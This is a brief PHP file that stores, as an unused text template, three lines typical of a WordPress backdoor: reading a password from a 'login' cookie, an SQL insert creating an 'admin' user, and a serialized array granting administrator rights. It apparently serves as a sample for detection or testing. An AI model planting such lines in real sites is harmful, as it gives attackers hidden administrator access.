<?php
$template = <<<'PAGE'
if (isset($_COOKIE['login'])) { $password = $_COOKIE['login']; }
INSERT INTO {$table_prefix}users (user_login, user_pass) VALUES ('admin', 'hash');
a:1:{s:13:"administrator";b:1;}
PAGE;
